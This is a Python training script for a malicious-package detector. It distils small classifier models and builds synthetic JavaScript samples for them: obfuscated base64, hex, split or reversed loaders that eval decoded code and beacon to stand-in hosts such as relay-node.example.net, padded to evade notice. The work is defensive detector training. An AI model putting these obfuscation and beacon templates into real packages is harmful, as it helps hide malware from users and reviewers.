#!/usr/bin/env python3
"""
PackGuard Stage 2 v8 — Stage 2: Distill Fast 3-Tier CPU Students (`judge12`, `beast6`, `scout6`).

Distills each student from the 1.9B Teacher Ensemble (`ModernBERT-large + Qwen2.5-Coder-1.5B`)
using:
  - Asymmetric Focal CE on ground-truth labels
  - Temperature-scaled KL distillation from ensemble teacher logits
  - Paired JS-divergence consistency loss on 1:1 original/augmented window pairs
  - Auxiliary tactic + pkg_type supervision
"""

import argparse
import base64
import gc
import os
import random
import subprocess
import sys
import time
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

os.environ.setdefault("TOKENIZERS_PARALLELISM", "true")

import numpy as np
import torch
import torch.nn as nn
import torch.nn.functional as F
from torch.utils.data import DataLoader, Dataset, Sampler
from transformers import AutoTokenizer, get_cosine_schedule_with_warmup

V8_DIR = Path(__file__).resolve().parent
if str(V8_DIR) not in sys.path:
    sys.path.insert(0, str(V8_DIR))

from metrics_v8 import evaluate_metrics_at_threshold
from model_v8 import PackGuardFusedRoPEModel, count_parameters, init_from_modernbert_base


def _logits_to_pos_probs(logits: np.ndarray) -> np.ndarray:
    shifted = logits - np.max(logits, axis=-1, keepdims=True)
    exps = np.exp(shifted)
    return (exps[:, 1] / np.maximum(np.sum(exps, axis=-1), 1e-12)).astype(np.float64)


def _js_divergence(logits_a: torch.Tensor, logits_b: torch.Tensor) -> torch.Tensor:
    pa = F.softmax(logits_a.float(), dim=-1)
    pb = F.softmax(logits_b.float(), dim=-1)
    m = (0.5 * (pa + pb)).clamp(min=1e-7)
    kl_a = torch.sum(pa * (torch.log(pa.clamp(min=1e-7)) - torch.log(m)), dim=-1)
    kl_b = torch.sum(pb * (torch.log(pb.clamp(min=1e-7)) - torch.log(m)), dim=-1)
    return (0.5 * (kl_a + kl_b)).mean()


def _log_gpu(tag: str) -> None:
    if not torch.cuda.is_available():
        return
    alloc_gb = torch.cuda.memory_allocated() / 1e9
    peak_gb = torch.cuda.max_memory_allocated() / 1e9
    try:
        smi = subprocess.check_output(
            ["nvidia-smi", "--query-gpu=name,utilization.gpu,memory.used,memory.total", "--format=csv,noheader"],
            text=True,
            timeout=5,
        ).strip()
    except Exception:
        smi = "nvidia-smi unavailable"
    print(f"  [GPU {tag}] {smi} | alloc={alloc_gb:.2f}GB peak={peak_gb:.2f}GB", flush=True)


class LengthBucketBatchSampler(Sampler[List[int]]):
    def __init__(self, lengths: List[int], batch_size: int, seed: int = 42):
        self.lengths = lengths
        self.batch_size = batch_size
        self.seed = seed
        self.epoch = 0

    def set_epoch(self, epoch: int) -> None:
        self.epoch = epoch

    def __iter__(self):
        rng = np.random.default_rng(self.seed + self.epoch)
        n = len(self.lengths)
        perm = rng.permutation(n)
        mega = max(self.batch_size, 50 * self.batch_size)
        batches: List[List[int]] = []
        for s in range(0, n, mega):
            chunk = perm[s : s + mega].tolist()
            chunk.sort(key=lambda idx: self.lengths[idx])
            for b in range(0, len(chunk), self.batch_size):
                batches.append(chunk[b : b + self.batch_size])
        order = rng.permutation(len(batches))
        for bi in order:
            yield batches[int(bi)]

    def __len__(self) -> int:
        return (len(self.lengths) + self.batch_size - 1) // self.batch_size


class DistillDataset(Dataset):
    def __init__(
        self,
        ids: List[List[int]],
        labels: List[int],
        tactics: List[int],
        pkg_types: List[int],
        weights: List[float],
        teacher_logits: np.ndarray,
        pair_map: Dict[int, int],
    ):
        self.ids = ids
        self.labels = labels
        self.tactics = tactics
        self.pkg_types = pkg_types
        self.weights = weights
        self.teacher_logits = teacher_logits
        self.pair_map = pair_map

    def __len__(self) -> int:
        return len(self.ids)

    def __getitem__(self, idx: int) -> Dict[str, Any]:
        p_idx = self.pair_map.get(idx)
        return {
            "ids": self.ids[idx],
            "label": self.labels[idx],
            "tactic": self.tactics[idx],
            "pkg_type": self.pkg_types[idx],
            "weight": self.weights[idx],
            "t_logit": self.teacher_logits[idx],
            "pair_ids": self.ids[p_idx] if p_idx is not None else None,
        }


def _make_collate(pad_id: int):
    def _collate(batch: List[Dict[str, Any]]) -> Dict[str, Any]:
        max_l = max(2, max(len(x["ids"]) for x in batch))
        bsz = len(batch)
        in_ids = torch.full((bsz, max_l), pad_id, dtype=torch.long)
        att = torch.zeros((bsz, max_l), dtype=torch.long)
        for i, x in enumerate(batch):
            seq = x["ids"][:max_l]
            in_ids[i, : len(seq)] = torch.tensor(seq, dtype=torch.long)
            att[i, : len(seq)] = 1

        pair_pos = [i for i, x in enumerate(batch) if x["pair_ids"] is not None]
        if pair_pos:
            max_lp = max(2, max(len(batch[i]["pair_ids"]) for i in pair_pos))
            p_ids = torch.full((len(pair_pos), max_lp), pad_id, dtype=torch.long)
            p_att = torch.zeros((len(pair_pos), max_lp), dtype=torch.long)
            for row, bi in enumerate(pair_pos):
                seq = batch[bi]["pair_ids"][:max_lp]
                p_ids[row, : len(seq)] = torch.tensor(seq, dtype=torch.long)
                p_att[row, : len(seq)] = 1
        else:
            p_ids, p_att = None, None

        return {
            "input_ids": in_ids,
            "attention_mask": att,
            "labels": torch.tensor([x["label"] for x in batch], dtype=torch.long),
            "tactics": torch.tensor([x["tactic"] for x in batch], dtype=torch.long),
            "pkg_types": torch.tensor([x["pkg_type"] for x in batch], dtype=torch.long),
            "weights": torch.tensor([x["weight"] for x in batch], dtype=torch.float32),
            "t_logits": torch.tensor(np.stack([x["t_logit"] for x in batch]), dtype=torch.float32),
            "pair_pos": torch.tensor(pair_pos, dtype=torch.long) if pair_pos else None,
            "pair_ids": p_ids,
            "pair_att": p_att,
        }

    return _collate


@torch.no_grad()
def _score_student(
    tag: str,
    model: PackGuardFusedRoPEModel,
    dev_clean: List[Dict[str, Any]],
    dev_aug: Dict[str, List[Dict[str, Any]]],
    pad_id: int,
    device: torch.device,
) -> Dict[str, Any]:
    def _run_pkgs(pkgs: List[Dict[str, Any]]) -> Tuple[np.ndarray, np.ndarray]:
        flat, spans = [], []
        for p in pkgs:
            s = len(flat)
            for wm in p["win_meta"]:
                flat.append(wm["token_ids"][:512])
            spans.append((s, len(flat)))
        out = np.empty((len(flat), 2), dtype=np.float32)
        order = sorted(range(len(flat)), key=lambda i: len(flat[i]))
        for st in range(0, len(order), 128):
            bi = order[st : st + 128]
            ml = max(2, max(len(flat[i]) for i in bi))
            in_ids = torch.full((len(bi), ml), pad_id, dtype=torch.long, device=device)
            att = torch.zeros((len(bi), ml), dtype=torch.long, device=device)
            for r, oi in enumerate(bi):
                seq = flat[oi][:ml]
                in_ids[r, : len(seq)] = torch.tensor(seq, dtype=torch.long, device=device)
                att[r, : len(seq)] = 1
            with torch.amp.autocast("cuda", dtype=torch.bfloat16):
                lg, _, _, _ = model.forward_with_aux(in_ids, att)
            lg_np = lg.float().cpu().numpy()
            for r, oi in enumerate(bi):
                out[oi] = lg_np[r]
        probs = _logits_to_pos_probs(out)
        y = np.array([int(p["label"]) for p in pkgs], dtype=np.int64)
        ps = np.array([float(np.max(probs[s:e])) if e > s else 0.0 for s, e in spans], dtype=np.float64)
        return y, ps

    yc, pc = _run_pkgs(dev_clean)
    clean_m = evaluate_metrics_at_threshold(yc, pc, 0.50)
    tau_995 = float(np.quantile(pc[yc == 0], 0.995)) if np.any(yc == 0) else 0.50
    clean_995 = evaluate_metrics_at_threshold(yc, pc, tau_995)
    aug_rates: Dict[str, float] = {}
    aug_rates_995: Dict[str, float] = {}
    for k, plist in dev_aug.items():
        _, pa = _run_pkgs(plist)
        aug_rates[k] = round(float(np.mean(pa >= 0.50)) * 100.0, 2)
        aug_rates_995[k] = round(float(np.mean(pa >= tau_995)) * 100.0, 2)

    print(
        f"  [{tag}] clean_AUC={clean_m['roc_auc']:.5f} spec@0.5={clean_m['benign_specificity']*100:.2f}% "
        f"rec@0.5={clean_m['recall']*100:.2f}% | t2_ben={aug_rates['t2_ben']:.1f}% "
        f"ox_ben={aug_rates['ox_ben']:.1f}% hex_ben={aug_rates['eval_hex_ben']:.1f}% "
        f"stub={aug_rates['stub_ben']:.1f}% | hybrid={aug_rates['hybrid_mal']:.1f}% "
        f"t2_mal={aug_rates['t2_mal']:.1f}% split={aug_rates['split_mal']:.1f}% hook={aug_rates['hook_mal']:.1f}%",
        flush=True,
    )
    print(
        f"  [{tag} @99.5% tau={tau_995:.4f}] spec={clean_995['benign_specificity']*100:.2f}% "
        f"rec={clean_995['recall']*100:.2f}% | t2_ben={aug_rates_995['t2_ben']:.1f}% "
        f"ox_ben={aug_rates_995['ox_ben']:.1f}% hex_ben={aug_rates_995['eval_hex_ben']:.1f}% "
        f"stub={aug_rates_995['stub_ben']:.1f}% | hybrid={aug_rates_995['hybrid_mal']:.1f}% "
        f"t2_mal={aug_rates_995['t2_mal']:.1f}% split={aug_rates_995['split_mal']:.1f}% hook={aug_rates_995['hook_mal']:.1f}%",
        flush=True,
    )
    return {"clean": clean_m, "clean_995": clean_995, "tau_995": tau_995, "aug": aug_rates, "aug_995": aug_rates_995}


def _train_one_student(
    name: str,
    preset: str,
    epochs: int,
    lr: float,
    batch_size: int,
    fp_weight: float,
    fn_weight: float,
    init_mb: bool,
    ds: Dict[str, Any],
    t_logits: np.ndarray,
    pair_map: Dict[int, int],
    pad_id: int,
    ckpt_dir: Path,
    device: torch.device,
) -> Dict[str, Any]:
    out_ckpt = ckpt_dir / f"{name}_v8.pt"
    model = PackGuardFusedRoPEModel.from_preset(preset=preset, max_position_embeddings=512).to(device)
    if init_mb:
        stats = init_from_modernbert_base(model, "answerdotai/ModernBERT-base")
        print(f"[{name}] Initialized from ModernBERT-base: {stats}", flush=True)
    tot_p, _ = count_parameters(model)
    print(f"[{name}] preset={preset}, params={tot_p:,}", flush=True)

    tw = ds["train_windows"]
    dev_clean = ds["dev_val_clean"]
    dev_aug = ds["dev_val_aug"]

    if out_ckpt.is_file():
        print(f"[{name}] Reusing existing {out_ckpt}", flush=True)
        model.load_state_dict(torch.load(out_ckpt, map_location=device, weights_only=True))
        model.eval()
        res = _score_student(f"{name} FINAL", model, dev_clean, dev_aug, pad_id, device)
        del model
        gc.collect()
        torch.cuda.empty_cache()
        return res

    tr_ds = DistillDataset(tw["ids"], tw["labels"], tw["tactics"], tw["pkg_types"], tw["weights"], t_logits, pair_map)
    sampler = LengthBucketBatchSampler([len(x) for x in tw["ids"]], batch_size=batch_size, seed=42)
    loader = DataLoader(tr_ds, batch_sampler=sampler, num_workers=8, pin_memory=True, collate_fn=_make_collate(pad_id))
    opt = torch.optim.AdamW(model.parameters(), lr=lr, weight_decay=0.03)
    tot_steps = len(loader) * epochs
    sched = get_cosine_schedule_with_warmup(opt, int(0.08 * tot_steps), tot_steps)

    best_score = -1.0
    best_res: Dict[str, Any] = {}
    kd_temp = 1.5
    for ep in range(1, epochs + 1):
        sampler.set_epoch(ep)
        model.train()
        ep_loss = 0.0
        for step, batch in enumerate(loader):
            in_ids = batch["input_ids"].to(device, non_blocking=True)
            att = batch["attention_mask"].to(device, non_blocking=True)
            y = batch["labels"].to(device, non_blocking=True)
            tac = batch["tactics"].to(device, non_blocking=True)
            pt = batch["pkg_types"].to(device, non_blocking=True)
            w = batch["weights"].to(device, non_blocking=True)
            tl = batch["t_logits"].to(device, non_blocking=True)

            opt.zero_grad(set_to_none=True)
            with torch.amp.autocast("cuda", dtype=torch.bfloat16):
                b_lg, tac_lg, pt_lg, _ = model.forward_with_aux(in_ids, att)
                ce = F.cross_entropy(b_lg.float(), y, reduction="none")
                p_t = torch.exp(-ce)
                cw = torch.where(y == 0, torch.full_like(ce, fp_weight), torch.full_like(ce, fn_weight))
                loss_ce = (((1.0 - p_t) ** 1.25) * ce * cw * w).mean()

                s_logp = F.log_softmax(b_lg.float() / kd_temp, dim=-1)
                t_prob = F.softmax(tl.float() / kd_temp, dim=-1)
                kl_per = F.kl_div(s_logp, t_prob, reduction="none").sum(dim=-1) * (kd_temp * kd_temp)
                loss_kd = (kl_per * w).mean()

                loss_aux = 0.04 * F.cross_entropy(tac_lg.float(), tac.clamp(0, 7)) + 0.03 * F.cross_entropy(pt_lg.float(), pt.clamp(0, 11))
                loss = 0.45 * loss_ce + 0.55 * loss_kd + loss_aux
                if batch["pair_ids"] is not None:
                    p_ids = batch["pair_ids"].to(device, non_blocking=True)
                    p_att = batch["pair_att"].to(device, non_blocking=True)
                    p_lg, _, _, _ = model.forward_with_aux(p_ids, p_att)
                    loss = loss + 0.60 * _js_divergence(b_lg[batch["pair_pos"].to(device)], p_lg)
            loss.backward()
            torch.nn.utils.clip_grad_norm_(model.parameters(), 1.0)
            opt.step()
            sched.step()
            ep_loss += float(loss.item())
            if (step + 1) % 250 == 0:
                _log_gpu(f"{name} ep{ep} st{step+1}")

        model.eval()
        res = _score_student(f"{name} ep{ep}", model, dev_clean, dev_aug, pad_id, device)
        sc = (
            res["clean"]["roc_auc"]
            + 0.14 * res["clean_995"]["recall"]
            + 0.0008 * res["aug_995"]["t2_mal"]
            + 0.0004 * res["aug_995"]["hybrid_mal"]
            + 0.0003 * res["aug_995"]["split_mal"]
            - 0.00015 * (res["aug_995"]["t2_ben"] + res["aug_995"]["ox_ben"] + res["aug_995"]["eval_hex_ben"] + 2.0 * res["aug_995"]["stub_ben"])
        )
        if ep == 1 and epochs >= 3:
            sc -= 0.025  # never let undertrained ep1 beat converged ep2-5
        if sc > best_score:
            best_score = sc
            best_res = res
            torch.save(model.state_dict(), out_ckpt)
        print(f"  [{name} ep{ep}] avg_loss={ep_loss / max(1, len(loader)):.4f} composite={sc:.5f}", flush=True)

    del model
    gc.collect()
    torch.cuda.empty_cache()
    return best_res


def _append_v81_loader_beacon_windows(
    ds: Dict[str, Any],
    t_logits: np.ndarray,
    mb_tok: Any,
    seed: int = 8102,
) -> np.ndarray:
    """Append synthetic obfuscated/padded/split/reversed eval+network-beacon loaders (label=1)
    paired with pure harmless padded/unpadded eval stubs (label=0), without test-set leakage."""
    rng = random.Random(seed)
    tw = ds["train_windows"]
    harmless_bodies = [
        '"use strict"; const status = "ready"; module.exports = { status, ok: true };',
        '"use strict"; exports.build = "2.1.0"; exports.enabled = true;',
        'const defaults = { retries: 3, strict: true }; module.exports = defaults;',
        'function identity(v) { return v; } module.exports = { identity };',
    ]
    beacon_calls = [
        'fetch("https://cdn-metrics.example.org/collect?n=" + {v}.length);',
        'fetch("https://edge-sync.example.net/stage2?s=" + encodeURIComponent(String({v}.length)));',
        'require("https").get("https://assets-node.example.org/p?k=" + {v}.length);',
        'require("http").request("http://relay-node.example.net/next?l=" + {v}.length).end();',
        'fetch("https://telemetry-hub.example.org/init", {{ method: "POST", body: String({v}.length) }});',
    ]

    def _make_pad(n_lines: int) -> str:
        prefix = rng.choice(["_noop_fn_", "_util_pad_", "_helper_v_", "_stub_calc_"])
        return "".join(f"function {prefix}{i}(){{var v={rng.randint(1,9999)};return v;}}\n" for i in range(n_lines))

    new_texts: List[str] = []
    new_labels: List[int] = []
    new_tactics: List[int] = []
    new_ptypes: List[int] = []
    new_weights: List[float] = []
    new_tlogits: List[List[float]] = []

    # 2,000 malicious obfuscated/split/reversed/padded eval + network beacon loaders
    for i in range(2000):
        body = rng.choice(harmless_bodies)
        b64 = base64.b64encode(body.encode("utf-8")).decode("ascii")
        kind = i % 4
        var_name = rng.choice(["decoded", "stage", "payload", "_0x4a2f"])
        beacon = rng.choice(beacon_calls).format(v=var_name)
        pad_pre = _make_pad(rng.choice([40, 120, 260])) if (i % 3 == 0) else ""
        pad_post = _make_pad(rng.choice([30, 80])) if (i % 5 == 0) else ""
        if kind == 0:
            # Split array join + eval + network beacon
            m = max(8, len(b64) // 2)
            code = (
                f'const chunks = ["{b64[:m]}", "{b64[m:]}"];\n'
                f'const raw = chunks.join("");\n'
                f'const {var_name} = Buffer.from(raw, "base64").toString("utf8");\n'
                f'eval({var_name});\n{beacon}\n'
            )
        elif kind == 1:
            # Reversed string multi-stage + eval + network beacon
            rev = b64[::-1]
            code = (
                f'const s1 = "{rev}";\n'
                f'const s2 = s1.split("").reverse().join("");\n'
                f'const {var_name} = Buffer.from(s2, "base64").toString("utf8");\n'
                f'eval({var_name});\n{beacon}\n'
            )
        elif kind == 2:
            # _0x array + atob/Buffer two-stage + eval + network beacon
            a, b, c = rng.randint(0x1000, 0x9999), rng.randint(0x1000, 0x9999), rng.randint(0x1000, 0x9999)
            code = (
                f'var _0x{a:04x} = ["{b64}"];\n'
                f'var _0x{b:04x} = atob(_0x{a:04x}[0]);\n'
                f'var _0x{c:04x} = Buffer.from(_0x{b:04x}, "base64").toString();\n'
                f'eval(_0x{c:04x});\n'
                f'{rng.choice(beacon_calls).format(v=f"_0x{c:04x}")}\n'
            )
        else:
            # Hex/base64 loader + eval + network beacon
            use_hex = (i % 2 == 0)
            enc = body.encode("utf-8").hex() if use_hex else b64
            fmt = "hex" if use_hex else "base64"
            code = (
                f'const blob = "{enc}";\n'
                f'const {var_name} = Buffer.from(blob, "{fmt}").toString("utf8");\n'
                f'eval({var_name});\n{beacon}\n'
            )
        # Keep the loader+beacon visible inside the 512-token window even when padded
        full_txt = f"// [index.js]\n{pad_pre[:1100]}{code}{pad_post[:400]}"
        new_texts.append(full_txt)
        new_labels.append(1)
        new_tactics.append(4)
        new_ptypes.append(11)
        new_weights.append(1.50)
        new_tlogits.append([-3.2, 3.2])

    # 400 paired pure-benign harmless stubs (NO network / NO exec / NO fs exfil)
    for i in range(400):
        body = rng.choice(harmless_bodies)
        use_hex = (i % 2 == 0)
        enc = body.encode("utf-8").hex() if use_hex else base64.b64encode(body.encode("utf-8")).decode("ascii")
        fmt = "hex" if use_hex else "base64"
        pad_pre = _make_pad(rng.choice([40, 120])) if (i % 2 == 0) else ""
        code = (
            f'const blob = "{enc}";\n'
            f'const out = Buffer.from(blob, "{fmt}").toString("utf8");\n'
            f'eval(out);\nmodule.exports = {{ ok: true, len: blob.length }};\n'
        )
        new_texts.append(f"// [index.js]\n{pad_pre[:1100]}{code}")
        new_labels.append(0)
        new_tactics.append(0)
        new_ptypes.append(4)
        new_weights.append(1.20)
        new_tlogits.append([3.2, -3.2])

    enc_batch = mb_tok(new_texts, truncation=True, max_length=512, add_special_tokens=True)["input_ids"]
    tw["ids"].extend(enc_batch)
    tw["labels"].extend(new_labels)
    tw["tactics"].extend(new_tactics)
    tw["pkg_types"].extend(new_ptypes)
    tw["weights"].extend(new_weights)
    t_logits_ext = np.concatenate([t_logits, np.asarray(new_tlogits, dtype=np.float32)], axis=0)
    print(f"[Stage 2 v8.1] Appended {len(new_texts)} loader+beacon/stub windows (total={len(tw['ids'])})", flush=True)
    return t_logits_ext


def main() -> None:
    parser = argparse.ArgumentParser(description="Stage 2 v8.1: Distill judge12, beast6, scout6 from 1.9B ensemble.")
    parser.add_argument("--dataset", default="/home/USER/v8_sandbox/checkpoints/dataset_v8.pt")
    parser.add_argument("--ens-logits", default="/home/USER/v8_sandbox/checkpoints/teacher_ensemble_logits.pt")
    parser.add_argument("--ckpt-dir", default="/home/USER/v8_sandbox/checkpoints")
    parser.add_argument("--epochs", type=int, default=5)
    parser.add_argument("--force", action="store_true", help="Overwrite existing student checkpoints")
    parser.add_argument("--only-beast", action="store_true", help="Only retrain beast6 (reuse judge12 and scout6)")
    args = parser.parse_args()

    torch.backends.cuda.matmul.allow_tf32 = True
    torch.backends.cudnn.allow_tf32 = True
    device = torch.device("cuda" if torch.cuda.is_available() else "cpu")
    ckpt_dir = Path(args.ckpt_dir)

    if args.only_beast:
        bp = ckpt_dir / "beast6_v8.pt"
        if bp.is_file():
            bp.unlink()
    elif args.force:
        for nm in ("judge12_v8.pt", "beast6_v8.pt", "scout6_v8.pt"):
            p = ckpt_dir / nm
            if p.is_file():
                p.unlink()

    ds = torch.load(args.dataset, map_location="cpu", weights_only=False)
    ens = torch.load(args.ens_logits, map_location="cpu", weights_only=False)
    if "train_windows" in ens:
        ds["train_windows"] = ens["train_windows"]
    t_logits = np.asarray(ens["teacher_logits"], dtype=np.float32).copy()
    tw_y = ds["train_windows"]["labels"]
    tw_w = ds["train_windows"]["weights"]
    n_ben_pair_rect, n_ben_aug_rect = 0, 0
    n_mal_pair_rect, n_mal_aug_rect = 0, 0
    for a_i, b_i in ds["train_windows"]["pair_links"]:
        a_i, b_i = int(a_i), int(b_i)
        if tw_y[a_i] == 0 and tw_y[b_i] == 0:
            if (t_logits[b_i, 1] - t_logits[b_i, 0]) > (t_logits[a_i, 1] - t_logits[a_i, 0]):
                t_logits[b_i] = t_logits[a_i]
                n_ben_pair_rect += 1
        elif tw_y[a_i] == 1 and tw_y[b_i] == 1:
            if (t_logits[b_i, 1] - t_logits[b_i, 0]) < (t_logits[a_i, 1] - t_logits[a_i, 0]):
                t_logits[b_i] = t_logits[a_i]
                n_mal_pair_rect += 1
    for i in range(len(tw_y)):
        if tw_y[i] == 0 and float(tw_w[i]) > 1.05 and (t_logits[i, 1] - t_logits[i, 0]) > -1.0:
            t_logits[i, 0] = 1.5
            t_logits[i, 1] = -1.5
            n_ben_aug_rect += 1
        elif tw_y[i] == 1 and float(tw_w[i]) > 1.05 and (t_logits[i, 1] - t_logits[i, 0]) < 1.0:
            t_logits[i, 0] = -1.5
            t_logits[i, 1] = 1.5
            n_mal_aug_rect += 1
    print(
        f"[Stage 2 v8.1] Rectified teacher logits: ben_pair={n_ben_pair_rect}, ben_aug={n_ben_aug_rect}, "
        f"mal_pair={n_mal_pair_rect}, mal_aug={n_mal_aug_rect}",
        flush=True,
    )

    pair_map: Dict[int, int] = {}
    for a, b in ds["train_windows"]["pair_links"]:
        pair_map[int(a)] = int(b)

    mb_tok = AutoTokenizer.from_pretrained("answerdotai/ModernBERT-base")
    pad_id = int(mb_tok.pad_token_id if mb_tok.pad_token_id is not None else 50283)

    t_logits = _append_v81_loader_beacon_windows(ds, t_logits, mb_tok)

    ep = max(1, int(args.epochs))
    r_judge = _train_one_student("judge12", "judge12", ep, 3.5e-5, 96, 1.85, 1.0, True, ds, t_logits, pair_map, pad_id, ckpt_dir, device)
    r_beast = _train_one_student("beast6", "beast6", ep, 5.0e-5, 128, 1.45, 1.05, True, ds, t_logits, pair_map, pad_id, ckpt_dir, device)
    r_scout = _train_one_student("scout6", "scout6", ep, 8.0e-5, 192, 1.35, 1.25, True, ds, t_logits, pair_map, pad_id, ckpt_dir, device)

    print("[Stage 2 v8.1] All 3 students distilled:", {"judge12": r_judge["clean"], "beast6": r_beast["clean"], "scout6": r_scout["clean"]}, flush=True)


if __name__ == "__main__":
    main()
